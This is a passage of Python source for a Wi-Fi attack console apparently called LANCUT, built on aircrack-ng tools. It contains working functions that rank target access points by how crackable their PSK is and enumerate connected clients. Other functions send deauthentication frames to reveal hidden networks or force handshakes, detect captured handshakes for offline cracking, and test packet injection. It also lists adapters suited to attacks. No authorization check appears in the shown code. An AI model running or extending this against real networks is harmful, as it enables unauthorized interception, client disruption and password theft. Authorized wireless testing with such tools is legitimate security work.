            fstr = f"  {NEON_YELLOW}•captured{RESET}"
        ptag = f"  {YELLOW}[PMF]{RESET}" if s.get("pmf") else ""
        print(f"    {i:>2}  {mark}  {act}  {a['power']:>4}  {_band_cell(a)} "
              f"{_chan_num(a):>3}  {crack} {sec}  {a['bssid']:<17}  {a['essid']}"
              f"{_wps_tag(a)}{fstr}{ptag}")
    print(f"    {DIM}ACTIVITY = devices on the net + how recently one was heard "
          f"(●now = live) · ✓ = offline PSK crackable · WPS = fast Pixie win · "
          f"[PMF] = deauth-resistant{RESET}")

    # Smart default: the list is sorted best-first (activity, then signal), so
    # #1 IS the best target — press Enter to take it.
    choice = aps[ask_int("select target AP ([Enter] = best, #1)", 1, len(aps),
                         default=1) - 1]
    # Honest expert verdict on the chosen target's security.
    s = classify_security(choice)
    col = _sec_color(s["kind"])
    print()
    print(f"  {col}● {BOLD}{s['label']}{RESET}")
    for ln in _wrap(s["verdict"], 64):
        print(f"    {GHOST}{ln}{RESET}")
    if not s["psk_crackable"]:
        warn(f"{s['label']}: capturing a handshake/PMKID here will NOT yield a "
             f"password — it's not a PSK network. (See verdict above.)")
    if s["pmf"]:
        warn("PMF / 802.11w is in play — deauth will NOT drop clients on this "
             "target, so you can't force a handshake that way.")
    if choice["clients"] == 0 and s["psk_crackable"]:
        warn("this AP has NO associated clients — a 4-way handshake can't be "
             "captured until a device connects. Pick one with a green count, or "
             "use a clientless PMKID attempt.")
    return choice


def enumerate_clients(iface, ap, seconds, workdir):
    """Park on the AP's channel to reliably discover connected clients."""
    bssid, channel = ap["bssid"], ap["channel"]
    prefix = os.path.join(workdir, "clients")
    for old in glob.glob(prefix + "-*.csv"):   # clear stale so -01 is reused
        try:
            os.remove(old)
        except OSError:
            pass

    info(f"watching {BOLD}{ap['essid']}{RESET} on channel {channel} for "
         f"{seconds}s to find connected clients ...")
    proc = subprocess.Popen(
        ["airodump-ng", "-c", str(channel), "--bssid", bssid,
         "--write", prefix, "--output-format", "csv",
         "--write-interval", "1", iface],
        stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
    )
    clients = {}
    try:
        for remaining in range(seconds, 0, -1):
            _csv = _newest_csv(prefix)
            _, stations = parse_airodump_csv(_csv) if _csv else ([], [])
            for s in stations:
                if s["bssid"].upper() == bssid.upper():
                    clients[s["mac"].upper()] = s
            _clear_screen()
            print(f"{BOLD}{BLUE}  live client scan{RESET}  "
                  f"{ap['essid']} ({fmt_channel(ap)})   "
                  f"{remaining:2d}s left   {CYAN}Ctrl-C to stop{RESET}")
            print(f"  {GREEN}{len(clients)}{RESET} client(s) online\n")
            if clients:
                print(f"  {BOLD}{'PWR':>4}  {'PACKETS':>7}  CLIENT MAC{RESET}")
                for s in clients.values():
                    print(f"  {s['power']:>4}  {s.get('packets', '?'):>7}  "
                          f"{s['mac']}")
            else:
                print(f"  {DIM}waiting for clients to transmit…{RESET}")
            time.sleep(1)
    except KeyboardInterrupt:
        pass
    finally:
        _stop(proc)
        print()
    return list(clients.values())


def watch_devices(state, ap, seconds=0):
    """Live 'who's on this network and how busy are they' monitor.

    Parks the card on the AP's channel and watches ONLY this BSSID's associated
    stations, redrawing once a second. For each device it shows: signal bars, the
    MAC + OUI vendor / device guess, total frames seen, a LIVE packets-per-second
    activity meter (real delta between snapshots — idle · light · active · busy ·
    HOT), and how long ago it was last heard. seconds=0 runs until Ctrl-C.

    OPSEC: this is receive-only — it parks and listens, transmitting NOTHING
    (on-air: silent). It can't conjure a rate it hasn't measured, so a device's
    first frame shows '?' until the next second gives a real delta.
    """
    iface = state.get("iface")
    workdir = state.get("workdir") or "."
    bssid = (ap.get("bssid") or "").upper()
    channel = ap.get("channel")
    if not iface or state.get("offline"):
        warn("live activity needs a wireless card in monitor mode (you're "
             "offline / no iface) — showing the last scan's data instead.")
        return _static_devices(state, ap)
    if not str(channel).isdigit():
        warn(f"{ap.get('essid') or bssid}: unknown channel — can't park the "
             "radio to watch it live. Re-scan this AP first.")
        return _static_devices(state, ap)

    prefix = os.path.join(workdir, "watch")
    for old in glob.glob(prefix + "-*.csv"):
        try:
            os.remove(old)
        except OSError:
            pass
    proc = subprocess.Popen(
        ["airodump-ng", "-c", str(channel), "--bssid", bssid,
         "--write", prefix, "--output-format", "csv",
         "--write-interval", "1", iface],
        stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
    )
    seen = {}            # MAC → latest station dict (survives flicker)
    prev = {}            # MAC → (packets, monotonic) for the live rate
    essid = str(ap.get("essid") or bssid)
    tick = 0
    try:
        while True:
            tick += 1
            _csv = _newest_csv(prefix)
            _, stations = parse_airodump_csv(_csv) if _csv else ([], [])
            here = [s for s in stations if (s.get("bssid") or "").upper() == bssid]
            _annotate_live_rates(here, prev, time.monotonic())
            now = time.time()
            for s in here:
                seen[(s.get("mac") or "").upper()] = s
            # Sort busiest-first, then by signal — the active devices lead.
            devs = sorted(seen.values(),
                          key=lambda s: ((s.get("pps") or -1), _ap_power(s)),
                          reverse=True)
            total_pps = sum(s.get("pps") or 0 for s in devs)

            _clear_screen()
            _top(f"// LIVE · {essid[:26]}",
                 f"{NEON_GREEN}●{RESET} {GHOST}ch {channel} · receive-only{RESET}")
            _row(f" {GHOST}{bssid}{RESET}  "
                 f"{_signal_bars(ap.get('power'))} {_dbm(ap.get('power'))}"
                 f"{GHOST}dBm{RESET}",
                 f"{NEON_CYAN}{len(devs)}{RESET} device(s)  "
                 f"{NEON_YELLOW}{total_pps:4.0f}/s{RESET} total")
            _sep()
            if devs:
                _row(f" {GHOST}{'SIGNAL':<7} {'DEVICE':<24} {'ACTIVITY':<22} "
                     f"{'SEEN':>4}{RESET}")
                # Each device is 2 rows; budget to the real screen so the frame
                # never scrolls, and say honestly how many are off-screen.
                cap = max(1, (shutil.get_terminal_size((100, 40))[1] - 11) // 2)
                for s in devs[:cap]:
                    vend, dcls = fingerprint_client(s)
                    who = (" · ".join(t for t in (vend, dcls) if t)
                           or "unknown device")
                    mac = (s.get("mac") or "??")
                    left = (f" {_signal_bars(s.get('power'))} "
                            f"{NEON_PINK}{mac}{RESET}")
                    _row(left)
                    _row(f"   {GHOST}{who[:22]:<22}{RESET} "
                         f"{_activity_meter(s.get('pps'))}  "
                         f"{_age_tag(_sta_age(s, now))}")
                if len(devs) > cap:
                    _row(f" {GHOST}… {len(devs) - cap} more device(s) off-screen "
                         f"— resize the terminal taller to see all{RESET}")
            else:
                _row(f" {DIM}no associated devices yet — waiting for one to "
                     f"transmit…{RESET}")
            _sep()
            left_lbl = f"{max(0, seconds - tick)}s left" if seconds else "running"
            _row(f" {GHOST}live packet rate = real traffic right now · "
                 f"Ctrl-C to stop{RESET}",
                 f"{GHOST}{left_lbl}{RESET}")
            _bot()
            if seconds and tick >= seconds:
                break
            time.sleep(1)
    except KeyboardInterrupt:
        pass
    finally:
        _stop(proc)
        print()
    # Fold what we saw back into the map so the rest of the panel benefits.
    merged = list(seen.values())
    if merged:
        state["stations"] = _merge_stations(state.get("stations", []), merged)
    return merged


def _static_devices(state, ap):
    """Offline fallback for watch_devices: list this AP's devices from the LAST
    scan with their recorded activity (total frames + how long ago each was last
    heard). No live rate is possible without the radio, so none is shown — we
    never fake a 'live' number. Returns the device list."""
    bssid = (ap.get("bssid") or "").upper()
    devs = [s for s in state.get("stations", [])
            if (s.get("bssid") or "").upper() == bssid]
    now = time.time()
    devs.sort(key=lambda s: (_sta_packets(s), _ap_power(s)), reverse=True)
    essid = str(ap.get("essid") or bssid)
    _clear_screen()
    _top(f"// DEVICES · {essid[:24]}", f"{GHOST}from last scan (no live radio){RESET}")
    _row(f" {GHOST}{bssid}{RESET}", f"{NEON_CYAN}{len(devs)}{RESET} device(s)")
    _sep()
    if devs:
        _row(f" {GHOST}{'SIGNAL':<7} {'DEVICE':<26} {'FRAMES':>8} {'SEEN':>5}{RESET}")
        for s in devs:
            vend, dcls = fingerprint_client(s)
            who = (" · ".join(t for t in (vend, dcls) if t) or "unknown device")
            _row(f" {_signal_bars(s.get('power'))} "
                 f"{NEON_PINK}{(s.get('mac') or '??')}{RESET}")
            _row(f"   {GHOST}{who[:24]:<24}{RESET} "
                 f"{NEON_CYAN}{_sta_packets(s):>8}{RESET} "
                 f"{_age_tag(_sta_age(s, now))}")
    else:
        _row(f" {DIM}no devices recorded on this network in the last scan.{RESET}")
    _sep()
    _row(f" {GHOST}run this on a live card for real-time packets-per-second"
         f"{RESET}")
    _bot()
    ask("press Enter", default="")
    return devs


def reveal_hidden(state, ap, seconds=30, active=False):
    """Uncloak a hidden-ESSID network by parking on its channel until airodump
    learns the real name. A cloaked AP omits its SSID from beacons, but the name
    still travels in the clear whenever a client (re)associates or probes it — so
    LISTENING is enough; airodump fills the ESSID in as soon as it hears one. With
    active=True we nudge one associated client with a single deauth so it
    reconnects and spills the name sooner.

    OPSEC: passive mode is receive-only (silent). active mode sends ONE directed
    deauth per second to a real client — noisy and only if you ask. Honest: if no
    client ever talks to the AP, the name cannot be revealed and we say so, never
    inventing one. Returns the revealed ESSID or None.
    """
    iface = state.get("iface")
    bssid = (ap.get("bssid") or "").upper()
    channel = ap.get("channel")
    if state.get("offline") or not iface:
        warn("revealing a hidden name needs a monitor-mode card (you're offline).")
        return None
    if not str(channel).isdigit():
        warn("unknown channel for this AP — re-scan it before trying to reveal.")
        return None
    if active and state.get("injection") is False:
        warn("card can't inject — falling back to passive listen for the name.")
        active = False

    workdir = state.get("workdir") or "."
    prefix = os.path.join(workdir, "reveal")
    for old in glob.glob(prefix + "-*.csv"):
        try:
            os.remove(old)
        except OSError:
            pass
    proc = subprocess.Popen(
        ["airodump-ng", "-c", str(channel), "--bssid", bssid,
         "--write", prefix, "--output-format", "csv",
         "--write-interval", "1", iface],
        stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
    )
    mode = f"{RED}active (1 deauth/s){RESET}" if active else f"{NEON_GREEN}passive{RESET}"
    found = None
    try:
        for remaining in range(seconds, 0, -1):
            _csv = _newest_csv(prefix)
            aps2, stations2 = parse_airodump_csv(_csv) if _csv else ([], [])
            for a2 in aps2:
                if (a2.get("bssid") or "").upper() == bssid and not _is_hidden(a2):
                    found = a2.get("essid")
                    break
            if found:
                break
            if active:
                # nudge a known associated client (or broadcast) to reassociate
                clients = [s["mac"] for s in stations2
                           if (s.get("bssid") or "").upper() == bssid]
                tgt = clients[0] if clients else "FF:FF:FF:FF:FF:FF"
                run(deauth_cmd(1, bssid, tgt, iface))
            _clear_screen()
            print(f"{BOLD}{BLUE}  revealing hidden network{RESET}  {bssid}  "
                  f"ch {channel}  [{mode}]  {remaining:2d}s left  "
                  f"{CYAN}Ctrl-C to stop{RESET}")
            print(f"  {GHOST}waiting for a client to (re)associate so the name "
                  f"leaks in the clear…{RESET}")
            time.sleep(1)
    except KeyboardInterrupt:
        pass
    finally:
        _stop(proc)
        print()
    if found:
        ok(f"revealed: {BOLD}{NEON_GREEN}{found}{RESET}  ({bssid})")
        # write the real name back into the live map
        for a2 in state.get("aps", []):
            if (a2.get("bssid") or "").upper() == bssid:
                a2["essid"] = found
        ap["essid"] = found
        _save_scan(state)
    else:
        warn("name not revealed — no client (re)associated in that window. Try "
             "again (longer, or active) when a device is using the network.")
    return found


def choose_client(clients):
    if not clients:
        warn("no clients online right now; will broadcast deauth to the AP "
             "(only captures if a device connects on its own)")
        return "FF:FF:FF:FF:FF:FF"
    ok(f"{BOLD}{len(clients)}{RESET} client(s) online")
    print()
    info("connected clients:")
    print(f"    {BOLD}{'#':>2}  {'PWR':>4}  {'PACKETS':>7}  {'CLIENT MAC':<17}  "
          f"DEVICE{RESET}")
    print(f"    {BOLD} 0{RESET}                     broadcast (all clients)")
    for i, s in enumerate(clients, 1):
        vendor, dclass = fingerprint_client(s)
        tag = " · ".join(t for t in (vendor, dclass) if t) or ""
        print(f"    {i:>2}  {s['power']:>4}  {s.get('packets', '?'):>7}  "
              f"{s['mac']:<17}  {GHOST}{tag}{RESET}")
    # Smart default: a single targeted client (#1) is both easier and quieter
    # than a broadcast deauth. Press Enter to take it, or 0 to broadcast.
    idx = ask_int("select client ([Enter] = #1 · 0 = broadcast)", 0,
                  len(clients), default=1)
    return "FF:FF:FF:FF:FF:FF" if idx == 0 else clients[idx - 1]["mac"]


# ─── handshake detection helpers ─────────────────────────────────────────────
def _looks_like_pcap(path):
    """True only if the file starts with a real pcap or pcapng magic number.
    A cheap 4-byte read that rejects empty/truncated/garbage files BEFORE they
    reach aircrack-ng — which otherwise spins on a malformed header until the
    timeout. A non-pcap can't contain a handshake, so this is strictly correct."""
    try:
        with open(path, "rb") as fh:
            head = fh.read(4)
    except OSError:
        return False
    return head in (
        b"\xd4\xc3\xb2\xa1", b"\xa1\xb2\xc3\xd4",   # pcap  (us, both endians)
        b"\x4d\x3c\xb2\xa1", b"\xa1\xb2\x3c\x4d",   # pcap  (ns, both endians)
        b"\x0a\x0d\x0d\x0a",                         # pcapng section header
    )


def has_handshake(cap_file, bssid):
    if not os.path.exists(cap_file):
        return False
    if not _looks_like_pcap(cap_file):      # empty/garbage → no handshake, fast
        return False
    # IMPORTANT (aircrack-ng 1.7): do NOT pass `-b <bssid>` here. With `-b`,
    # aircrack skips the network LISTING and jumps straight to cracking, printing
    # only "N potential targets / Please specify a dictionary" — it never emits
    # the per-network "(N handshake)" text, so a handshake-detection grep always
    # came back False even for genuinely crackable captures (confirmed on the
    # Rockyou.txt test net: aircrack -w cracks it, but -b listing shows nothing).
    # Running WITHOUT -b prints the full table — one row per BSSID with its real
    # handshake count — which is what we parse. stdin=DEVNULL so a prompt can't
    # block; timeout bounds a malformed file (a valid cap parses well under 30s).
    out = capture(["aircrack-ng", cap_file], timeout=30)
    tgt = (bssid or "").strip().lower()
    for line in out.splitlines():
        low = line.lower()
        if "handshake" not in low:
            continue
        if tgt and tgt not in low:           # not the target AP's row — skip
            continue
        m = re.search(r"\((\d+)\s+handshake", low)
        if m and int(m.group(1)) > 0:
            return True
    return False


def injection_test(iface, retries=1, quiet=False, channels=None):
    """Check whether the card can actually inject (crucial for Realtek rtw88).

    `aireplay-ng --test` only reports success if an AP on the CURRENT channel
    answers, so a card parked on an empty channel looks broken even when it
    isn't. We sweep EVERY channel the radio supports (all 2.4 GHz, plus every
    5 GHz channel on dual-band cards) and accept the first success — so no
    reachable AP on any band is missed. A truly flaky chip (e.g. rtw88_8821ce)
    can still pass one run and fail the next; that's the hardware, not the test.
    """
    if channels is None:
        channels = supported_channels(iface_phy(iface)) or ["1", "6", "11"]
    if not quiet:
        info(f"testing packet injection across {len(channels)} channel(s) "
             f"(all supported bands) ...")
    tried = []
    for attempt in range(retries + 1):
        for ch in channels:
            if run(["iw", "dev", iface, "set", "channel", ch]).returncode != 0:
                continue                       # card won't tune here, skip
            if ch not in tried:
                tried.append(ch)
            low = capture(["aireplay-ng", "--test", iface]).lower()
            if "injection is working" in low:
                if not quiet:
                    ok(f"injection is working on this card (channel {ch})")
                return True
        if attempt < retries:
            time.sleep(1)
    if not quiet:
        warn("injection does NOT appear to work on this card "
             f"(swept {len(tried)} channel(s), {retries + 1} pass(es)).")
        warn("Realtek rtw88 (incl. 8821ce) injection is partial/unreliable — "
             "deauth may land occasionally but mostly fails. Passive capture "
             "and PMKID can still work; for reliable deauth use an adapter with "
             "an injection-capable chipset (RTL8812AU / MT7612U / AR9271).")
    return False


def card_driver(iface):
    """Kernel driver backing an interface (e.g. rtw88_8821cu, ath9k_htc)."""
    for name in (iface, iface.replace("mon", "")):
        link = f"/sys/class/net/{name}/device/driver/module"
        try:
            return os.path.basename(os.path.realpath(link))
        except OSError:
            continue
    return "?"


def injection_blocked(state, action):
    """Honest gate for an action that REQUIRES packet injection (deauth, WPS,
    PMKID). Returns True if the caller should STOP — the card can't inject and
    the user declined. The card limit is real; this never fakes a workaround, it
    just tells the truth before the action stalls on a non-injecting card."""
    iface = state.get("iface") or ""
    drv = (card_driver(iface) or "").lower() if iface else ""
    known_bad = any(x in drv for x in ("rtw88", "8821ce", "8822ce", "8821cu"))
    if not (state.get("injection") is False or known_bad):
        return False
    warn(f"{RED}{drv or 'this card'} can't inject{RESET} — {action} needs to "
         f"transmit.")
    info("It'll stall waiting for a reply. Hardware limit, not the panel.")
    if any(x in drv for x in ("rtw88", "8821", "8822")):
        info("Passive capture works; active attacks need a USB adapter "
             "(RTL8812AU / AR9271 / MT7612U).")
    return not ask(f"run {action} anyway? [y/N]",
                   default="n").lower().startswith("y")


def can_set_channel(iface):
    """Verify the card actually honors a channel change (some drivers don't)."""
    for ch in ("1", "6", "11"):
        if run(["iw", "dev", iface, "set", "channel", ch]).returncode == 0:
            info_txt = capture(["iw", "dev", iface, "info"])
            m = re.search(r"channel\s+(\d+)", info_txt)
            if m and m.group(1) == ch:
                return True
    return False


def is_monitor(iface, phy):
    """True if `iface` is currently a monitor-type interface on `phy`."""
    for p, name, typ in interface_table():
        if name == iface and typ == "monitor":
            return True
    return False


def do_cardcheck(state):
    """Full card capability audit — monitor, driver, bands, channels, injection.

    Runs the same checks every time so you always know, before you rely on it,
    exactly what the adapter can and can't do.
    """
    iface = state["iface"]
    phy = iface_phy(iface)
    _clear_screen()
    _top()
    _row(f"{NEON_PINK}{BOLD}⚙ CARD CAPABILITY CHECK{RESET}",
         f"{GHOST}{iface} · {phy or '?'}{RESET}")
    _bot()
    print()

    def line(label, good, detail=""):
        mark = f"{GREEN}✓{RESET}" if good else f"{RED}✗{RESET}"
        print(f"  {mark} {label:<22} {GHOST}{detail}{RESET}")

    mon = is_monitor(iface, phy)
    line("monitor mode", mon, "active" if mon else "NOT in monitor mode")

    drv = card_driver(iface)
    line("driver / chipset", drv != "?", drv)

    mac = get_mac(iface)
    line("MAC address", bool(mac),
         f"{mac}  ({'spoofed' if _mac_hidden(state, mac) else 'hardware'})"
         if mac else "?")

    five = phy_has_5ghz(phy)
    six = phy_has_6ghz(phy)
    line("2.4 GHz band", True, "supported")
    line("5 GHz band", five, "supported" if five else "2.4 GHz only")
    line("6 GHz band (Wi-Fi 6E)", six,
         "supported — 6 GHz recon unlocked" if six else "not available")

    chans = supported_channels(phy)
    preview = ", ".join(chans[:16]) + ("…" if len(chans) > 16 else "")
    line("usable channels", bool(chans),
         f"{len(chans)} transmit channel(s): {preview}" if chans else "unknown")

    info("checking channel control …")
    chan = can_set_channel(iface)
    line("channel control", chan, "can hop channels" if chan
         else "driver won't set channel")

    txt = capture(["iw", "dev", iface, "info"])
    mtx = re.search(r"txpower\s+([\d.]+)\s*dBm", txt)
    if mtx:
        line("TX power", True, f"{mtx.group(1)} dBm")

    info(f"testing injection across all {len(chans) or 3} channel(s) "
         "(this can take a moment) …")
    inj = injection_test(iface, retries=1, quiet=True, channels=chans or None)
    line("packet injection", inj, "working on at least one channel" if inj
         else "not working on any channel (deauth will fail)")
    state["injection"] = inj
    probe_capabilities(state)      # refresh the cached caps after the real test

    print()
    print(f"  {NEON_CYAN}▸ summary{RESET}  {caps_badges(state)}")
    print()
    ready = mon and chan and inj
    if ready:
        ok(f"{BOLD}{GREEN}card is fully capture + attack ready{RESET}")
    elif mon and chan:
        warn("capture-capable, but injection failed — passive capture / PMKID "
             "only; deauth and active discovery won't transmit")
    elif mon:
        warn("monitor mode is up but channel control failed — scanning may be "
             "unreliable; try the other adapter")
    else:
        err("not in monitor mode — re-run the panel, or try another adapter")
    print()
    if ask("see the adapter advisor (what works now · what unlocks more)? [y/N]",
           default="n").strip().lower().startswith("y"):
        do_advisor(state)
    else:
        ask("press Enter to return to the panel", default="")


# Honest adapter guidance: real USB chipsets that inject on Linux, what each is
# good for, and WHY. No prices are invented — only rough street ranges, flagged
# approximate. These are facts about hardware, not claims about this tool.
_ADAPTER_RECS = [
    ("RTL8812AU", "Alfa AWUS036ACH, many clones", "2.4 + 5 GHz",
     "best all-rounder — dual-band, strong reliable injection; needs the "
     "aircrack-ng dkms driver (morrownr/8812au) on modern kernels", "~$30–45"),
    ("AR9271", "Alfa AWUS036NHA, TP-Link TL-WN722N v1 ONLY", "2.4 GHz only",
     "rock-solid, mac80211 in-kernel (ath9k_htc) — zero driver pain, the "
     "reliability pick. (v2/v3 of the WN722N are a DIFFERENT chip — avoid)",
     "~$15–35"),
    ("MT7612U", "Alfa AWUS036ACM, misc MediaTek", "2.4 + 5 GHz",
     "modern in-kernel mt76 driver, clean monitor+inject, good 5 GHz",
     "~$25–40"),
    ("MT7921AU", "Alfa AWUS036AXML (Wi-Fi 6E)", "2.4 + 5 + 6 GHz",
     "the only mainstream 6 GHz capture adapter; in-kernel mt7921u (no dkms), "
     "monitor mode solid. CAVEAT: active injection/deauth on this chip is "
     "kernel-dependent and less reliable than 8812AU/AR9271 — superb for 6 GHz "
     "recon + passive capture, but keep an 8812AU for heavy deauth/WPS. Needs "
     "kernel >=5.18; 6.17-6.18 had a monitor regression fixed in 6.19.x. "
     "Always confirm with Card Check (4) before relying on injection.",
     "~$40–55"),
    ("RT3070 / RT5370", "many cheap 'Kali' nano dongles", "2.4 GHz only",
     "cheapest injecting option, in-kernel rt2800usb; lower power/range",
     "~$8–15"),
]


# ─── the full adapter catalogue — "know every card" ──────────────────────────
# Real, widely-documented Linux Wi-Fi chipsets used for monitor mode / injection,
# grouped by driver family. Every fact here is about the hardware + its Linux
# driver (no invented adapters, no invented capabilities). `drivers` are the
# substrings that identify the chip in `card_driver()` output, so the catalogue
# can light up the card you actually have. Injection tiers (honest):
#   reliable  — in-kernel, rock-solid injection (ath9k)
#   good      — in-kernel, clean monitor+inject (mt76, rt2800usb)
#   dkms      — works well but needs an out-of-tree aircrack driver installed
#   kerneldep — injects but kernel/firmware-dependent + flaky (mt7921 6E)
#   limited   — in-kernel injection unreliable; a DKMS driver may rescue it
# Fields: (chipset, drivers, bands, tier, boards, note)
ADAPTER_DB = [
    ("ATHEROS — the reliability standard (in-kernel ath9k, no driver pain)", None,
     "", "hdr", "", ""),
    ("AR9271", ("ath9k_htc",), "2.4 GHz", "reliable",
     "Alfa AWUS036NHA · TP-Link TL-WN722N v1 ONLY · Panda PAU05",
     "the classic. mac80211 in-kernel, flawless monitor+inject. WN722N v2/v3 "
     "are a DIFFERENT chip (RTL8188EUS) — check the version."),
    ("AR9280 / AR9285 / AR9287", ("ath9k",), "2.4 + 5 GHz (9280)", "reliable",
     "many mini-PCIe laptop cards · some USB (AR7010)",
     "internal ath9k cards inject cleanly — a great built-in option if your "
     "laptop has one."),

    ("MEDIATEK — modern in-kernel mt76 (clean, no DKMS)", None, "", "hdr", "", ""),
    ("MT7612U", ("mt76x2u", "mt7612"), "2.4 + 5 GHz", "good",
     "Alfa AWUS036ACM · Netgear A6210",
     "the dual-band sweet spot — in-kernel, strong monitor+inject, good 5 GHz."),
    ("MT7610U", ("mt76x0u", "mt7610"), "2.4 + 5 GHz", "good",
     "various single-stream dongles",
     "single-stream dual-band mt76; fine for recon/capture."),
    ("MT7601U", ("mt7601u",), "2.4 GHz", "good",
     "cheap mini dongles",
     "budget 2.4-only mt76; injects, low range."),
    ("MT7921AU / MT7921U", ("mt7921",), "2.4 + 5 (+ 6 on AXML) GHz", "kerneldep",
     "Alfa AWUS036AXML (6E) · AWUS036AXM (no 6 GHz)",
     "Wi-Fi 6/6E, in-kernel mt7921u, monitor solid. Active injection/deauth is "
     "kernel-dependent + flaky — best for 6 GHz recon + passive capture."),

    ("RALINK (legacy MediaTek) — in-kernel rt2800usb (good inject)", None, "",
     "hdr", "", ""),
    ("RT3070 / RT5370 / RT5372", ("rt2800usb",), "2.4 GHz", "good",
     "Alfa AWUS036NH · Panda PAU05/PAU06 · many nano dongles",
     "cheap, reliable 2.4-only injector; in-kernel. Lower TX/range."),
    ("RT3572 / RT5572", ("rt2800usb",), "2.4 + 5 GHz", "good",
     "Alfa AWUS051NH · Panda PAU09 (Wireless-N dual-band)",
     "older but honest dual-band injectors, fully in-kernel."),

    ("REALTEK legacy — in-kernel, 2.4 GHz", None, "", "hdr", "", ""),
    ("RTL8187L", ("rtl8187",), "2.4 GHz", "good",
     "Alfa AWUS036H (the original hacker Alfa)",
     "ancient but in-kernel and injects — 2.4-only, still works."),
    ("RTL8188EUS", ("8188eu", "rtl8188eus"), "2.4 GHz", "dkms",
     "TP-Link TL-WN722N v2/v3 · Alfa AWUS036NEH",
     "needs the aircrack-ng 8188eus DKMS driver for solid monitor+inject."),
    ("RTL8192CU / 8192EU", ("rtl8xxxu", "8192cu", "8192eu"), "2.4 GHz", "dkms",
     "Alfa AWUS036NHR v2 · Panda 300Mbps",
     "rtl8xxxu is in-kernel (basic); the DKMS 8192eu driver is better for "
     "injection."),

    ("REALTEK 802.11ac USB — need the aircrack DKMS driver", None, "", "hdr",
     "", ""),
    ("RTL8812AU", ("8812au", "88xxau", "rtl88xxau"), "2.4 + 5 GHz", "dkms",
     "Alfa AWUS036ACH / AWUS036AC · many clones",
     "THE popular dual-band attack adapter. Install morrownr/8812au DKMS — then "
     "strong, reliable injection + good power."),
    ("RTL8811AU / 8821AU", ("8811au", "8821au"), "2.4 + 5 GHz", "dkms",
     "Alfa AWUS036ACS · TP-Link Archer T2U Plus · Comfast",
     "single-stream cousins of the 8812AU; same morrownr/8812au DKMS driver."),
    ("RTL8814AU", ("8814au",), "2.4 + 5 GHz (4x4)", "dkms",
     "Alfa AWUS1900 · TP-Link Archer T9UH",
     "4-antenna powerhouse, longest range; morrownr/8814au DKMS. Power-hungry."),

    ("REALTEK rtw88/rtw89 — in-kernel, injection UNRELIABLE", None, "", "hdr",
     "", ""),
    ("RTL8821CE", ("8821ce",), "2.4 + 5 GHz", "limited",
     "internal laptop combo (Wi-Fi + BT) — PCIe",
     "monitor + both bands work; in-kernel rtw88 injection is unreliable (deauth/"
     "WPS/PMKID stall). No DKMS fix exists for this PCIe part — passive only."),
    ("RTL8822BU / 8822BE", ("8822bu", "8822be"), "2.4 + 5 GHz", "limited",
     "USB 'AC1200' dongles (Techkey etc.) · internal 8822BE",
     "in-kernel rtw88_8822bu injection is unreliable — BUT the out-of-tree "
     "morrownr/88x2bu DKMS driver can enable real monitor+injection on the USB "
     "8822BU. Worth installing if this is your adapter."),
    ("RTL8822CE / 8821CU", ("8822ce", "8821cu"), "2.4 + 5 GHz", "limited",
     "internal combo cards · some USB",
     "same rtw88 story — monitor yes, in-kernel injection unreliable."),
    ("RTL8852AE / 8852BE (Wi-Fi 6)", ("rtw89", "8852"), "2.4 + 5 GHz", "limited",
     "modern internal Wi-Fi 6 combo cards",
     "rtw89 in-kernel; monitor works, injection poor. Use a USB injector "
     "alongside."),
]

_TIER_UI = {
    "reliable":  (NEON_GREEN,  "✓ reliable inject"),
    "good":      (NEON_GREEN,  "✓ good inject"),
    "dkms":      (NEON_YELLOW, "△ needs DKMS driver"),
    "kerneldep": (NEON_YELLOW, "△ inject kernel-dependent"),
    "limited":   (RED,         "✗ inject unreliable"),
}


def _adapter_db_match(drv):
    """Catalogue entry whose driver signature matches a live driver name, or None.
    Lets the catalogue highlight the exact card you're running."""
    d = (drv or "").lower()
    if not d:
        return None
    for entry in ADAPTER_DB:
        drivers = entry[1]
        if drivers and any(sig in d for sig in drivers):
            return entry
    return None


def _render_adapter_catalogue(state):
    """The full adapter catalogue — every real Linux monitor/injection chipset,
    grouped by driver family, with the card you actually have highlighted. Pure
    hardware facts (no-fake); injection tiers are honest about what each needs."""
    _clear_screen()
    _top("// ADAPTER CATALOGUE", f"{GHOST}every card LANCUT knows{RESET}")
    _bot()
    # Which chipsets are live on THIS machine (match every wireless iface).
    live_sigs = set()
    here = []
    if not state.get("offline"):
        for name in (wireless_interfaces() or []):
            drv = card_driver(name)
            ent = _adapter_db_match(drv)
            if ent:
                live_sigs.add(ent[0])
                here.append((name, drv, ent))
    if here:
        print(f"\n  {NEON_GREEN}{BOLD}▌ ON THIS MACHINE{RESET}")
        for name, drv, ent in here:
            col, tlabel = _TIER_UI.get(ent[3], (GHOST, ent[3]))
            print(f"    {NEON_CYAN}{BOLD}{name}{RESET} {GHOST}{drv}{RESET}  "
                  f"→ {BOLD}{ent[0]}{RESET}  {col}{tlabel}{RESET}")
    print(f"\n  {GHOST}tier legend: {NEON_GREEN}✓ good/reliable{RESET}{GHOST} · "
          f"{NEON_YELLOW}△ needs DKMS / kernel-dependent{RESET}{GHOST} · "
          f"{RED}✗ unreliable{RESET}")
    for entry in ADAPTER_DB:
        chip, drivers, bands, tier, boards, note = entry
        if tier == "hdr":
            print(f"\n  {NEON_CYAN}{BOLD}▌ {chip}{RESET}")
            continue
        col, tlabel = _TIER_UI.get(tier, (GHOST, tier))
        mark = f"{NEON_GREEN}◉ YOURS{RESET} " if chip in live_sigs else ""
        print(f"    {mark}{BOLD}{chip}{RESET}  {GHOST}{bands}{RESET}  "
              f"{col}{tlabel}{RESET}")
        print(f"      {GHOST}boards:{RESET} {boards}")
        for ln in _wrap(note, PANEL_W - 6):
            print(f"      {GHOST}{ln}{RESET}")
    print(f"\n  {GHOST}all facts are about the hardware + its Linux driver — "
          f"nothing here is faked.{RESET}")
    ask("press Enter to return", default="")


def do_advisor(state):
    """Card Advisor — reads this machine's REAL radio and tells you, honestly,
    exactly what works now, what's blocked, and which USB adapter unlocks the
    rest. Nothing here is faked: capability comes from the live driver/injection
    test, and the recommendations are real Linux-injecting chipsets."""
    offline = bool(state.get("offline"))
    iface = state.get("iface")
    drv = (card_driver(iface) if iface else "") or ""
    inj = state.get("injection")
    phy = iface_phy(iface) if iface else None
    five = phy_has_5ghz(phy) if phy else False
    six = phy_has_6ghz(phy) if phy else False

    # Classify honestly from the live driver family + injection result.
    dl = drv.lower()
    if any(k in dl for k in _INJECT_CHIPDEP):
        verdict, vcol = ("monitor OK · injection kernel-dependent "
